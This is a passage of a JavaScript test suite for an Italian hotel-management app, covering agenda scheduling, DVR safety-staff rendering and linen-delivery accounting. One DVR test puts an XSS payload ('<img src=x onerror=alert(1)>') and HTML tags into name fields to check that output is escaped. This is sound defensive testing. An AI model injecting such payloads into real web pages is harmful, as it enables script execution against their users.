  ok('venerdi\' nel planning senza il mio nome: niente distinte', _agFissiDel('2026-12-11',new Set(),WD,{}).filter(function(t){return t.fisso==='distinte';}).length, 0);
  ok('sabato: solo i consumi',                       nomi(_agFissiDel('2026-12-12',new Set(),null,{})), 'Consumi Biancheria');
  ok('mercoledi\' senza turno noto: distinte, consumi, carrelli', nomi(_agFissiDel('2026-12-16',new Set(),null,{})), 'Consumi Biancheria,Distinte Raimondo,Distribuzione ai carrelli SoulArt');
  ok('prima della richiesta: niente',                _agFissiDel('2026-11-30',new Set(),null,{}).length, 0);
  ok('senza data: niente',                           _agFissiDel(AG_SENZA,new Set(),null,{}).length, 0);
  // Ordine DECA ogni 2 venerdi' dal 4/12, carrelli ogni mercoledi'; di riposo si spostano a giovedi'
  // (02/12/2026, QM). Nomi del planning inventati come sopra.
  var g0=function(d,v){return {label:d,date:d,shifts:{'Presta P.':v}};};
  var dove=function(iso,k,wd){var x=_agFissiDel(iso,new Set(),wd,{}).filter(function(t){return t.fisso===k;})[0];return x?x.giorno:'';};
  ok('DECA il 4 dicembre',                          dove('2026-12-04','deca',null), '2026-12-04');
  ok('DECA non il venerdi\' dopo',                  dove('2026-12-11','deca',null), '');
  // 18/12/2026, QM: da oggi il ritmo cambia — non il 18/12 ma il 25/12, poi ogni 2 venerdi'.
  ok('DECA non il 18/12 (ritmo cambiato)',          dove('2026-12-18','deca',null), '');
  ok('DECA il 25 dicembre',                         dove('2026-12-25','deca',null), '2026-12-25');
  ok('DECA non il 1 gennaio',                       dove('2027-01-01','deca',null), '');
  ok('DECA di nuovo dopo due settimane, l\'8 gennaio', dove('2027-01-08','deca',null), '2027-01-08');
  ok('il vecchio ritmo resta per il passato (4/12)', _agFissoDaId('agf-deca-2026-12-04').testo, 'Ordine DECA SoulArt e Art Resort');
  var WDD={giorni:[{label:'Ven 08/01',date:'2027-01-08',shifts:{'Presta P.':'R'}}]};
  var WDD3={giorni:[g0('2027-01-06','AC'),g0('2027-01-07','CC'),g0('2027-01-08','CC'),g0('2027-01-09','P')]};
  ok('DECA mai prima del 4 dicembre',               dove('2026-11-20','deca',null), '');
  var WD2={giorni:[{label:'Mer 16/12',date:'2026-12-16',shifts:{'Presta P.':'R'}},{label:'Ven 18/12',date:'2026-12-18',shifts:{'Presta P.':'R'}}]};
  ok('venerdi\' di riposo: DECA anticipato a giovedi\'', dove('2027-01-08','deca',WDD), '2027-01-07');
  ok('mercoledi\' di riposo: carrelli a giovedi\'',    dove('2026-12-16','carrelli',WD2), '2026-12-17');
  ok('mercoledi\' di lavoro: carrelli il mercoledi\'', dove('2026-12-09','carrelli',null), '2026-12-09');
  // Legionella ogni venerdi'; AC/CC come il riposo per chi si sposta, non per Distinte e Consumi (QM, 05/12/2026)
  var g=function(d,v){return {label:d,date:d,shifts:{'Presta P.':v}};};
  ok('Consumi Raimondo toccato prima: si vede Consumi Biancheria', _agVista([{id:'agf-consumi-2026-12-03',giorno:'2026-12-03',testo:'Consumi Raimondo',fatto:true,ts:1}],'2026-12-01',null,{})[0].testo, 'Consumi Biancheria');
  ok('un impegno mio con lo stesso nome non cambia', _agVista([{id:'ag1',giorno:'2026-12-03',testo:'Consumi Raimondo',ts:1}],'2026-12-01',null,{})[0].testo, 'Consumi Raimondo');
  ok('Legionella il venerdi\'',                      dove('2026-12-11','legionella',null), '2026-12-11');
  ok('Legionella mai prima dell\'11 dicembre',       dove('2026-12-04','legionella',null), '');
  ok('Legionella di riposo: al sabato',              dove('2026-12-18','legionella',WD2), '2026-12-19');
  var WD3={giorni:[g('2026-12-16','AC'),g('2026-12-17','CC'),g('2026-12-18','CC'),g('2026-12-19','P')]};
  ok('venerdi\' CC: DECA al giorno prima, ma giovedi\' CC → sabato', dove('2027-01-08','deca',WDD3), '2027-01-09');
  ok('venerdi\' CC: Legionella al sabato',           dove('2026-12-18','legionella',WD3), '2026-12-19');
  ok('mercoledi\' AC: carrelli giovedi\' CC → martedi\'', dove('2026-12-16','carrelli',WD3), '2026-12-15');
  ok('AC: Distinte e Consumi restano',               nomi(_agFissiDel('2026-12-16',new Set(),WD3,{}).filter(function(t){return t.fisso==='distinte'||t.fisso==='consumi';})), 'Consumi Biancheria,Distinte Raimondo');
  var WD4={giorni:[g('2026-12-17','CC'),g('2026-12-18','R'),g('2026-12-19','R')]};
  ok('tutti e due i lati occupati: il lato della voce', dove('2026-12-18','legionella',WD4), '2026-12-19');
  ok('spostato per CC: lo dice',                     /in programma ven 18 dic · CC/.test(_agRiga(_agFissoDaId('agf-legionella-2026-12-18',WD3,{}),false)), true);
  ok('spostato: ricorda il giorno in programma',    _agFissoDaId('agf-deca-2027-01-08',WDD,{}).daGiorno, '2027-01-08');
  ok('e lo dice sotto il testo',                    /in programma ven 8 gen · riposo/.test(_agRiga(_agFissoDaId('agf-deca-2027-01-08',WDD,{}),false)), true);
  (function(){
    var v=localStorage.getItem('qm_agenda'),ar=agRender,wd=weekData;
    localStorage.setItem('qm_agenda','[]');agRender=function(){};weekData=WDD;
    try{agSpunta('agf-deca-2027-01-08');var r=_agLeggi()[0];
      ok('spuntato da spostato: resta sul giovedi\'', r&&r.giorno+'|'+r.fatto, '2027-01-07|true');}
    finally{agRender=ar;weekData=wd;if(v==null)localStorage.removeItem('qm_agenda');else localStorage.setItem('qm_agenda',v);}
  })();
  // Nell'elenco vero (spuntato, spostato o tolto) non si rimette.
  var vi=_agVista([{id:'agf-consumi-2026-12-14',giorno:'2026-12-15',testo:'Consumi Biancheria',fatto:true,ts:1,fisso:'consumi'},
                   {id:'agf-distinte-2026-12-14',giorno:'2026-12-14',testo:'Distinte Raimondo',fatto:true,ts:1,fisso:'distinte',tolto:true}],'2026-12-14',null,{});
  ok('spostato o tolto non ricompare',               vi.filter(function(t){return t.giorno==='2026-12-14';}).length, 0);
  ok('la lapide non si vede',                        vi.some(function(t){return t.tolto;}), false);
  ok('ogni giorno ha il suo id fisso',               _agFissoDaId('agf-distinte-2026-12-07').giorno, '2026-12-07');
  ok('un id qualunque non e\' un fisso',              _agFissoDaId('ag123'), null);
  // Toccati diventano veri; eliminati lasciano la lapide. Niente scritto prima di toccarli.
  var vero=localStorage.getItem('qm_agenda'),ar=agRender,wd=weekData,lu=_agLunedi;
  localStorage.setItem('qm_agenda','[]');agRender=function(){};
  try{
    weekData=WD;
    ok('non si scrivono da soli',                   _agLeggi().length, 0);
    agSpunta('agf-consumi-2026-12-07');
    var c=_agLeggi().filter(function(t){return t.id==='agf-consumi-2026-12-07';})[0];
    ok('spuntato: entra nell\'elenco, fatto',        !!c&&c.fatto&&c.testo, 'Consumi Biancheria');
    agElimina('agf-distinte-2026-12-07');
    var d=_agLeggi().filter(function(t){return t.id==='agf-distinte-2026-12-07';})[0];
    ok('eliminato: resta la lapide',                 !!d&&d.tolto&&d.fatto, true);
    ok('e non ricompare',                            _agLeggiVista().some(function(t){return t.id==='agf-distinte-2026-12-07';}), false);
  }finally{agRender=ar;}
  // Disegnati nella settimana, non nei giorni di riposo.
  localStorage.setItem('qm_agenda','[]');
  var box={innerHTML:''},ge=document.getElementById;
  document.getElementById=function(id){return id==='agenda-content'?box:null;};
  try{_agLunedi='2026-12-07';agRender();}finally{document.getElementById=ge;weekData=wd;_agLunedi=lu;}
  var h=box.innerHTML,i=h.indexOf('class="ag-week"'),sett=h.slice(i);
  var giorno=function(iso){var a=sett.indexOf('data-iso="'+iso+'"');var b=sett.indexOf('data-iso="',a+10);return sett.slice(a,b<0?undefined:b);};
  ok('lunedi\' 7 li mostra',                         /Distinte Raimondo[\s\S]*Consumi Biancheria|Consumi Biancheria[\s\S]*Distinte Raimondo/.test(giorno('2026-12-07')), true);
  ok('martedi\' 8 (riposo) no',                      /Raimondo/.test(giorno('2026-12-08')), false);
  ok('giovedi\' 10 solo i consumi',                  /Consumi Biancheria/.test(giorno('2026-12-10'))&&!/Distinte/.test(giorno('2026-12-10')), true);
  ok('si spuntano come gli altri',                   /agSpunta\('agf-consumi-2026-12-10'\)/.test(giorno('2026-12-10')), true);
  if(vero==null)localStorage.removeItem('qm_agenda');else localStorage.setItem('qm_agenda',vero);
})();

// L'Agenda nella composizione della Registration Cards (01/12/2026, QM: «anche agenda nuovo stile»).
sez('Agenda nella composizione della Registration Cards');
(function(){
  var oggi=_agOggi(),dom=_agPiuGiorni(oggi,1),lunP=_agPiuGiorni(_agLunediDi(oggi),7);
  var vero=localStorage.getItem('qm_agenda'),lu=_agLunedi,ge=document.getElementById,box={innerHTML:''};
  var disegna=function(l,lun){localStorage.setItem('qm_agenda',JSON.stringify(l));
    document.getElementById=function(id){return id==='agenda-content'?box:null;};
    var fx=AG_FISSI;AG_FISSI=[];   // qui si contano solo gli impegni scritti: i fissi hanno i loro controlli
    try{_agLunedi=lun||null;agRender();}finally{document.getElementById=ge;_agLunedi=lu;AG_FISSI=fx;}
    return box.innerHTML;};
  var h=disegna([
    {id:'o1',giorno:oggi,testo:'<i>Chiamare tende',ora:'10:00',fatto:false,ts:1},
    {id:'o2',giorno:oggi,testo:'Firmare DDT',fatto:false,ts:2},
    {id:'o3',giorno:oggi,testo:'Fatto stamattina',fatto:true,ts:3},
    {id:'d1',giorno:dom,testo:'Domani soltanto',fatto:false,ts:4},
    {id:'n1',giorno:lunP,testo:'La prossima',fatto:false,ts:5},
    {id:'s1',giorno:AG_SENZA,testo:'Senza giorno',fatto:false,ts:6}]);
  var w=h.indexOf('class="ag-week"'),testa=h.slice(0,w);
  ok('tutta la pagina in una cornice',              /^<div class="inv5-cornice ag5">/.test(h), true);
  ok('i div si aprono e si chiudono pari',          (h.match(/<div[\s>]/g)||[]).length, (h.match(/<\/div>/g)||[]).length);
  ok('una sola settimana, coi 7 giorni',            (h.match(/class="ag-week"/g)||[]).length+'|'+(h.slice(w).match(/class="ag-day[^"]*" data-iso="\d/g)||[]).length, '1|7');
  ok('il titolo dice quante cose oggi',             /class="inv5-t">2 cose da fare oggi</.test(testa), true);
  ok('«Oggi» ha solo quelli da fare di oggi',       /Chiamare tende[\s\S]*Firmare DDT/.test(testa)&&!/Fatto stamattina|Domani soltanto/.test(testa), true);
  ok('la spunta di «Oggi» segna fatto',             testa.indexOf("agSpunta('o1')")>=0, true);
  ok('le voci di «Oggi» non si trascinano',         /data-id=/.test(testa.slice(0,testa.indexOf('ag-senza'))), false);
  ok('il testo di «Oggi» passa da _esc',            testa.indexOf('<i>Chiamare')<0&&testa.indexOf('&lt;i&gt;Chiamare')>=0, true);
  ok('«Da pianificare» a destra, sopra la settimana', /inv5-lato ag5-lato"><div class="ag-day ag-senza" data-iso="senza-data"/.test(testa), true);
  ok('tre riquadri: ritardo, fatti, prossima',      /In ritardo[\s\S]*Fatti questa settimana[\s\S]*Settimana prossima/.test(testa), true);
  // di domenica «domani» e' gia' la settimana prossima: lì gli impegni sono due (06/12/2026)
  ok('la settimana prossima conta i suoi',          new RegExp('inv5-pn">'+(dom===lunP?2:1)+'<\\/span><div><div class="inv5-pt">Settimana prossima').test(testa), true);
  ok('niente «Rimasti indietro»',                   /Rimasti indietro/.test(h), false);
  h=disegna([{id:'o3',giorno:oggi,testo:'Fatto',fatto:true,ts:3}]);
  ok('tutto spuntato: «Tutto fatto per oggi»',      /class="inv5-t">Tutto fatto per oggi</.test(h), true);
  h=disegna([{id:'r1',giorno:_agPiuGiorni(oggi,-3),testo:'Vecchio',fatto:false,ts:1}]);
  ok('niente oggi: «Niente in programma oggi»',     /class="inv5-t">Niente in programma oggi</.test(h), true);
  ok('il ritardo e\' rosso',                        /inv5-pn ag5-rosso">1<\/span><div><div class="inv5-pt">In ritardo/.test(h), true);
  h=disegna([{id:'o1',giorno:oggi,testo:'Oggi in un\'altra settimana',fatto:false,ts:1}],'2027-03-01');
  ok('anche su un\'altra settimana «Oggi» e\' oggi', /class="inv5-t">1 cosa da fare oggi</.test(h), true);
  if(vero==null)localStorage.removeItem('qm_agenda');else localStorage.setItem('qm_agenda',vero);
})();

// Il DVR nella composizione della Registration Cards (01/12/2026, QM).
sez('DVR nella composizione della Registration Cards');
(function(){
  var salva=JSON.stringify(DVR_DATA),oggi=new Date(),gg=function(n){var d=new Date(oggi);d.setDate(d.getDate()+n);return d.toISOString().slice(0,10);};
  DVR_DATA.geriart={visite:[{id:'v1',nome:'Rossi Mario'},{id:'v9',nome:'Abdelrahim Abdalla'}],art37:[{id:'a1',nome:'Rossi Mario'},{id:'a2',nome:'<b>Bianchi Anna'},{id:'a9',nome:'Abdelrahim Abdalla'}],antincendio:[],primosoccorso:[],
    estintori:[],legionella:[],rspp:[{id:'r1',nome:'Esposito Carlo'}],rls:[],preposto:[],dvrdoc:[{id:'d1',nome:'Rev. 3',dataEv:'2025-01-10'},{id:'d2',nome:'Rev. 4',dataEv:'2026-08-03'}],
    dipendenti:[{id:'e1',nome:'Rossi Mario',mansione:'Receptionist',contratto:'Tempo indeterminato'},{id:'e2',nome:'<b>Bianchi Anna',mansione:'Cameriera ai piani',contratto:'Tempo determinato',scadenzaContratto:gg(10)},
      {id:'e0',nome:'Corduas Vincenzo'},{id:'e3',nome:'Presta Pierpaolo',mansione:'Quality Manager'},{id:'e4',nome:'Amorese Sara',mansione:'Addetta colazioni'},
      {id:'e5',nome:'Esempio Uno',mansione:'Jolly'},{id:'e6',nome:'Esempio Due',mansione:'Receptionist',reparto:'amministrazione'},{id:'e9',nome:'Abdelrahim Abdalla',mansione:'Reception'}]};
  var so=_dvrSoc;_dvrSoc='geriart';
  try{var h=_dvrTesta('geriart');}finally{_dvrSoc=so;}
  var q=function(id){return h.indexOf("dvrEmpOpenModal('"+id+"')");},rp=function(t){return h.indexOf('<span>'+t+'</span>');};
  ok('il titolo conta chi ha documenti mancanti',   /class="inv5-t">5 dipendenti con documenti mancanti</.test(h), true);
  ok('Corduas non e\' nell\'elenco (QM)',            /Corduas/.test(h), false);
  ok('reparti nell\'ordine: Reception, Housekeeping, Breakfast, Amministrazione', rp('Reception')<rp('Housekeeping')&&rp('Housekeeping')<rp('Breakfast')&&rp('Breakfast')<rp('Amministrazione')&&rp('Reception')>0, true);
  ok('ognuno nel suo reparto (dalla mansione)',     rp('Reception')<q('e1')&&q('e1')<rp('Housekeeping')&&rp('Housekeeping')<q('e2')&&q('e2')<rp('Breakfast')&&rp('Breakfast')<q('e4'), true);
  ok('Presta e\' Reception (QM), anche da Quality Manager', rp('Reception')<q('e3')&&q('e3')<rp('Housekeeping'), true);
  ok('il reparto scelto vale piu\' della mansione', rp('Amministrazione')<q('e6')&&q('e6')<rp('Senza reparto'), true);
  ok('chi non si capisce: «Senza reparto»',         rp('Senza reparto')>0&&rp('Senza reparto')<q('e5'), true);
  ok('dall\'organico dei turni se la mansione non dice niente', _dvrReparto({nome:'Maddaloni Mario'}), 'reception');
  var ord=_dvrOrdinaReparto('reception',[{nome:'Zeta Anna'},{nome:'Abdelrahim Abdalla'},{nome:'Presta Pierpaolo'},{nome:'Bianco Luca'}]).map(function(d){return d.nome.split(' ')[0];}).join(',');
  ok('Reception: Presta, poi alfabetico, il notturno in fondo', ord, 'Presta,Bianco,Zeta,Abdelrahim');
  ord=_dvrOrdinaReparto('reception',[{nome:'Grieco Valeria'},{nome:'Amato Luca'},{nome:'Vatiero Rosa'}]).map(function(d){return d.nome.split(' ')[0];}).join(',');
  ok('BOOKING ELITE: prima Vatiero, Grieco in fondo', ord, 'Vatiero,Amato,Grieco');
  ok('Grieco e\' notturna',                         _dvrNotturno({nome:'Grieco Valeria',mansione:'Receptionist'}), true);
  ok('Basile e\' Manutenzione',                     _dvrReparto({nome:'Basile Gennaro',mansione:'Facchino'}), 'manutenzione');
  ok('un manutentore va in Manutenzione',           _dvrReparto({nome:'Nuovo Nome',mansione:'Manutentore'}), 'manutenzione');
  ok('Ivasco e\' Amministrazione',                  _dvrReparto({nome:'Ivasco Laura',mansione:'Receptionist'}), 'amministrazione');
  var be=DVR_DATA.bookingelite;DVR_DATA.bookingelite={visite:[],art37:[],dipendenti:[{id:'b1',nome:'Grieco Valeria'},{id:'b2',nome:'Ivasco Laura'},{id:'b3',nome:'Vatiero Rosa'},{id:'b4',nome:'Basile Gennaro'}]};
  _dvrSoc='bookingelite';try{var hb=_dvrTesta('bookingelite');}finally{_dvrSoc=so;DVR_DATA.bookingelite=be;}
  ok('BOOKING ELITE disegnata: Vatiero, Grieco notturna, Basile in Manutenzione, Ivasco General Manager',
     /Vatiero Rosa[\s\S]*Grieco Valeria <span class="dvr5-nott">notturno[\s\S]*<span>Manutenzione<\/span>[\s\S]*Basile Gennaro[\s\S]*<span>Amministrazione<\/span>[\s\S]*Ivasco Laura <span class="dvr5-nott">general manager/.test(hb), true);
  ok('Manutenzione prima di Amministrazione',       DVR_REPARTI.map(function(r){return r[0];}).join(), 'reception,housekeeping,breakfast,manutenzione,amministrazione');
  ok('il notturno e\' scritto, ultimo della Reception', /Abdelrahim Abdalla <span class="dvr5-nott">notturno/.test(h)&&q('e1')<q('e9')&&q('e3')<q('e1')&&q('e9')<rp('Housekeeping'), true);
  ok('a chi manca la visita: pastiglia rossa',      /Bianchi Anna[\s\S]*?dvr5-pill no"[^>]*>Visita[\s\S]*?dvr5-pill"[^>]*>Art. 37/.test(h), true);
  ok('contratto vicino alla scadenza: arancio',     /dvr5-ambra">scade il/.test(h), true);
  ok('il nome apre la modifica, il cestino elimina', h.indexOf("dvrEmpOpenModal('e2')")>=0&&h.indexOf("dvrEmpDelete('e2')")>=0, true);
  ok('i nomi passano da _esc',                      h.indexOf('<b>Bianchi')<0&&h.indexOf('&lt;b&gt;Bianchi')>=0, true);
  ok('organigramma: RSPP col suo nome',             /RSPP<\/span><b class="dvr5-nomi"><span>Esposito Carlo<\/span>/.test(h), true);
  ok('organigramma: Preposto, RLS, antincendio, primo soccorso, RSPP', /Preposto[\s\S]*RLS[\s\S]*Addetti antincendio[\s\S]*Addetti primo soccorso[\s\S]*RSPP[\s\S]*Documento DVR/.test(h.slice(h.indexOf('Organigramma'))), true);
  ok('ruolo scoperto in rosso',                     /Preposto<\/span><b class="dvr5-nomi inv5-rosso">non indicato</.test(h), true);
  ok('del DVR l\'ultima revisione',                 /Rev\. 4 · 03\/08\/2026/.test(h)&&!/Rev\. 3/.test(h), true);
  ok('niente piu\' tre riquadri',                   /inv5-passi/.test(h), false);
  ok('i div si aprono e si chiudono pari',          (h.match(/<div[\s>]/g)||[]).length, (h.match(/<\/div>/g)||[]).length);
  ['v2|<b>Bianchi Anna','v3|Presta Pierpaolo','v4|Amorese Sara','v5|Esempio Uno','v6|Esempio Due'].forEach(function(x){var p=x.split('|');DVR_DATA.geriart.visite.push({id:p[0],nome:p[1]});DVR_DATA.geriart.art37.push({id:'a'+p[0],nome:p[1]});});
  // La protezione anche nei riquadri di sotto e nelle schede (QM, 01/12/2026).
  DVR_DATA.geriart.estintori=[{id:'x1',nome:'<img src=x onerror=alert(1)>',tipo:'<b>Polvere'}];
  var lst={innerHTML:'',style:{}},gid=document.getElementById;
  document.getElementById=function(id){return id==='dvr-list-estintori'?lst:null;};
  _dvrSoc='geriart';try{dvrRenderPanel('estintori');}finally{document.getElementById=gid;_dvrSoc=so;}
  ok('nei riquadri i nomi passano da _esc',         lst.innerHTML.indexOf('<img')<0&&lst.innerHTML.indexOf('<b>Polvere')<0&&lst.innerHTML.indexOf('&lt;img')>=0, true);
  ok('le schede di modifica proteggono i valori',   /value="\$\{_esc\(it\?\.nome\)\}"/.test(String(dvrOpenModal))&&/value="\$\{_esc\(it\?\.nome\)\}"/.test(String(dvrEmpOpenModal))&&/_esc\(it\?\.note\)/.test(String(dvrEmpOpenModal)), true);
  ok('il reparto scelto si salva',                  /reparto:/.test(String(dvrSaveEntry))&&/dvr-f-reparto/.test(String(dvrEmpOpenModal)), true);
  _dvrSoc='geriart';try{h=_dvrTesta('geriart');}finally{_dvrSoc=so;}
  ok('tutto a posto: «Documentazione completa»',    /class="inv5-t">Documentazione completa</.test(h), true);
  ok('DVR: la data scritta anche come versione si legge una volta', _dvrDocTesto({nome:'29/07/2025',dataEv:'2025-07-29'}), '29/07/2025');
  ok('DVR: versione e data',                        _dvrDocTesto({nome:'Rev. 4',dataEv:'2026-08-03'}), 'Rev. 4 · 03/08/2026');
  DVR_DATA.geriart.antincendio=[{id:'z1',nome:'Uno'},{id:'z2',nome:'Due'},{id:'z3',nome:'Tre'}];
  _dvrSoc='geriart';try{h=_dvrTesta('geriart');}finally{_dvrSoc=so;}
  ok('organigramma: un nome per riga, tutti',       /<span>Uno<\/span><span>Due<\/span><span>Tre<\/span>/.test(h), true);
  // Finestre affiancate: conta la larghezza della pagina, non dello schermo.
  var cl=function(w){var c={};var el={clientWidth:w,classList:{toggle:function(k,v){c[k]=v;}}};_qmPagLarghezza(el);return (c['pag-stretta']?'S':'-')+(c['pag-strettissima']?'S':'-');};
  ok('pagina larga: due colonne',                   cl(1300), '--');
  ok('finestra a meta\' schermo: una colonna',      cl(930), 'S-');
  ok('pagina strettissima: come lo smartphone',     cl(630), 'SS');
  ok('dopo ogni salvataggio la testata si rifà',     /dvrRenderWarnings\(\)/.test(String(dvrSave)), true);
  DVR_DATA=JSON.parse(salva);
})();

sez('Consumo Biancheria: il pulsante della consegna resta spento finche\' «Ha portato» non e\' tutto scritto (12/11, 16/11/2026)');
(function(){
  var Q=function(n){var q=_biaVuote();q.Federa=n;return q;};
  var i=BIA_VOCI.indexOf('Federa');
  var val=function(n){return BIA_VOCI.map(function(v,j){return j===i?String(n):'0';});};
  var vuota=function(){var x=val(20);x[0]='';return x;};
  ok('consegna nuova, tutte le caselle scritte: acceso',    _biaPuoRegistrare(false,Q(20),val(20)), true);
  ok('consegna nuova, anche tutti 0: acceso',               _biaPuoRegistrare(false,Q(20),val(0)),  true);
  ok('consegna nuova, una casella vuota: spento',           _biaPuoRegistrare(false,Q(20),vuota()), false);
  ok('gia\' registrata, niente cambiato: spento',           _biaPuoRegistrare(true,Q(20),val(20)),  false);
  ok('gia\' registrata, un numero cambiato: acceso',        _biaPuoRegistrare(true,Q(20),val(25)),  true);
  ok('gia\' registrata, una casella svuotata: spento',      _biaPuoRegistrare(true,Q(20),vuota()),  false);
  ok('il pulsante nasce spento se non confermato',          /id="bia-registra"[^>]*\$\{regOn\?'':'disabled'\}/.test(String(biaRender)), true);
  ok('la casella aggiorna lo stato del pulsante',           /_biaStatoRegistra\(\)/.test(String(biaAggiornaDelta)), true);
  // 16/11/2026: consegna nuova con caselle VUOTE, niente spunta «corrispondono alla distinta».
  ok('consegna nuova: caselle vuote, non piene del dovuto', /att===null\?0:att/.test(String(biaRender))||!/ric===''/.test(String(biaRender)), false);
  ok('la spunta «corrispondono alla distinta» non c\'e\' piu\'', /corrispondono alla distinta|bia-conferma/.test(String(biaRender)), false);
  ok('casella vuota: nessuna differenza calcolata',         /String\(er\.value\)\.trim\(\)===''/.test(String(biaAggiornaDelta)), true);
})();

sez('Consumo Biancheria: dotazione da contratto, quanti pezzi nostri restano a Raimondo (12/11/2026)');
(function(){
  var prima=_bia,ph=_biaHotel,pg=_giac,sm=_biaStoMese;
  var V='Lenzuolo matrimoniale';
  var Q=function(n){var q=_biaVuote();q[V]=n;return q;};
  _biaHotel='sa';
  // Numeri della consegna reale del 26/09 (SoulArt): doveva 42, ha portato 30, dato 49.
  _bia={consumi:[],giri:[
    {id:'a',hotel:'sa',data:'24/09/2026',consegnato:Q(42),ricevuto:Q(60)},
    {id:'b',hotel:'sa',data:'26/09/2026',consegnato:Q(49),ricevuto:Q(30)},
    {id:'c',hotel:'sa',data:'29/09/2026',consegnato:Q(65),ricevuto:Q(60)},
    {id:'d',hotel:'sa',data:'01/10/2026',consegnato:Q(70),ricevuto:Q(60)}]};
  var dot={contratto:200,letti:44,armadio:30};
  var c=_biaDotConto(_bia.giri[1],V,dot);
  ok('26/09: in giro 44+30+30+49',                c.inGiro, 153);
  ok('26/09: restano a Raimondo 47',              c.riserva, 47);
  ok('26/09: 12 in meno con pezzi da lui = suo',  c.delta+' '+c.esito, '-12 suo');
  var c2=_biaDotConto(_bia.giri[2],V,dot);
  ok('29/09: +11 ma il saldo e\' ancora -1, e gliene resta 1', c2.saldo+' '+c2.riserva+' '+c2.esito, '-1 1 suo');
  ok('01/10: oltre il contratto',                 _biaDotConto(_bia.giri[3],V,dot).esito, 'oltre');
  ok('a zero e con ammanco: dotazione esaurita',  _biaDotConto(_bia.giri[3],V,{contratto:204,letti:44,armadio:30}).esito, 'esaurita');
  ok('prima consegna: niente dovuto, niente ammanco', _biaDotConto(_bia.giri[0],V,dot).esito, 'ok');
  // Il caso vero che ha corretto il giudizio (12/11/2026): Raimondo porta numeri tondi e
  // recupera. +10 e poi -3: il saldo e' +7, non e' un ammanco.
  var pb=_bia;
  _bia={consumi:[],giri:[
    {id:'p',hotel:'sa',data:'03/11/2026',consegnato:Q(20),ricevuto:Q(30)},
    {id:'q',hotel:'sa',data:'05/11/2026',consegnato:Q(40),ricevuto:Q(30)},
    {id:'r',hotel:'sa',data:'07/11/2026',consegnato:Q(25),ricevuto:Q(37)}]};
  var cr=_biaDotConto(_bia.giri[2],V,dot);
  ok('-3 con saldo positivo: in regola',          cr.delta+' '+cr.saldo+' '+cr.esito, '-3 7 ok');
  ok('il saldo si somma consegna dopo consegna',  JSON.stringify(_biaDotSaldi('sa',V)), '{"03/11/2026":0,"05/11/2026":10,"07/11/2026":7}');
  _bia.inizio={sa:'07/11/2026'};
  ok('prima della data di inizio non conta',      _biaDotSaldi('sa',V)['07/11/2026'], -3);
  ok('e torna con "Pezzi non rientrati"',         _biaDotSaldi('sa',V)['07/11/2026'], _biaSaldo('sa')[V]);
  _bia=pb;
  ok('senza «Ha portato» non si fa il conto',     _biaDotConto({id:'x',hotel:'sa',data:'03/10/2026',consegnato:Q(5),ricevuto:_biaVuote()},V,dot).esito, 'nodati');
  // Ogni tipologia ha il SUO contratto: il 200 e' delle sole matrimoniali.
  ok('SoulArt: 200 matrimoniali da contratto',    _biaDotCampo('sa',V,'contratto'), 200);
  ok('le federe non ereditano il 200',            _biaDotCampo('sa','Federa','contratto'), null);
  ok('Boutique: il contratto (25/11/2026)',       ['Lenzuolo matrimoniale','Lenzuolo singolo','Federa','Asciugamano viso','Asciugamano bidet','Telo doccia','Scendibagno'].map(function(x){return _biaDotCampo('bh',x,'contratto');}).join(' '), '300 120 300 300 300 300 100');
  ok('sui letti: l\'allestimento del SoulArt',     _biaDotLetti('sa',V)+' '+_biaDotLetti('sa','Federa'), '50 96');
  // Boutique: 9 matrimoniali + 1 tripla (2 matr. + 2 singole, 6 federe, 3 teli/viso/bidet).
  ok('Boutique: l\'allestimento delle 10 camere',  ['Lenzuolo matrimoniale','Lenzuolo singolo','Federa','Asciugamano viso','Asciugamano bidet','Telo doccia','Scendibagno'].map(function(x){return _biaDotLetti('bh',x);}).join(' '), '20 2 42 21 21 21 10');
  _bia.dotazione={sa:{camere:20},bh:{camere:'',Federa:{perCamera:''}}};_bia.dotazione.sa[V]={contratto:''};
  ok('col conteggio vale sempre l\'allestimento', _biaDotLetti('sa',V)+' '+_biaDotLetti('bh','Federa'), '50 42');
  var csSa=BIA_CONTA_HOTELS.sa;delete BIA_CONTA_HOTELS.sa;
  try{ok('senza conteggio le camere si cambiano dalla pagina', _biaDotLetti('sa',V), 40);}finally{BIA_CONTA_HOTELS.sa=csSa;}
  ok('svuotato a mano non torna al valore di partenza', _biaDotCampo('sa',V,'contratto'), null);
  delete _bia.dotazione;
  // L'armadio del SoulArt viene dalla Giacenza; senza conteggio il conto non si fa.
  _giac={movimenti:[],tipologie:null};
  ok('Giacenza mai contata: armadio sconosciuto', _biaDotArmadio('sa',V).n, null);
  ok('e il conto non e\' pronto',                 _biaDotPronta('sa',V), false);
  _giac={movimenti:[{id:'m',hotel:'sa',data:'06/09/2026',tipo:'conteggio',q:(function(){var o={};o[V]=30;o.Federa=60;return o;})()}],tipologie:null};
  ok('Giacenza contata: armadio 30',              _biaDotArmadio('sa',V).n, 30);
  ok('ogni tipologia ha il suo armadio',          _biaDotArmadio('sa','Federa').n, 60);
  ok('Boutique: armadio a mano, vuoto = 0',       _biaDotArmadio('bh',V).n+' '+_biaDotArmadio('bh',V).da, '0 manuale');
  ok('conto pronto: i tre numeri',                JSON.stringify(_biaDotDi('sa',V)), '{"contratto":200,"letti":50,"armadio":30}');
  ok('federe senza contratto: niente conto',      _biaDotDi('sa','Federa'), null);
  // Il riepilogo: saldo di Raimondo (-12+11-5 = -6) e l'ultima consegna.
  var r=_biaDotRiepilogo('sa',V);
  ok('riepilogo: saldo progressivo',              r.saldo, -6);
  ok('riepilogo: e\' lo stesso di "Pezzi non rientrati"', r.saldo, _biaSaldo('sa')[V]);
  ok('riepilogo: esito dell\'ultima consegna',     r.ultima&&(r.ultima.data+' '+r.ultima.esito), '01/10/2026 oltre');
  ok('riepilogo: il saldo c\'e\' anche senza contratto', _biaDotRiepilogo('sa','Federa').saldo+' '+_biaDotRiepilogo('sa','Federa').dot, '0 null');
  // Il pannello si disegna davvero, con una riga per tipologia.
  _biaStoMese='2026-09';_biaDotVoce=V;
  var html='';try{html=_biaDotPannello('sa');}catch(e){html='ERRORE '+e.message;}
  ok('il pannello si disegna',                    /ammanco suo/.test(html), true);
  ok('una riga per ogni tipologia',               BIA_VOCI_GIRO.every(function(v){return html.indexOf(BIA_DOT_PLURALE[v])>=0;}), true);
  ok('le tipologie senza contratto lo dicono',    /manca il contratto/.test(html), true);
  _biaDotVoce='Federa';
  var hf='';try{hf=_biaDotPannello('sa');}catch(e){hf='ERRORE '+e.message;}
  ok('dettaglio federe: manca il numero da contratto', /Federe: manca il numero da contratto/.test(hf), true);
  _biaDotVoce=V;
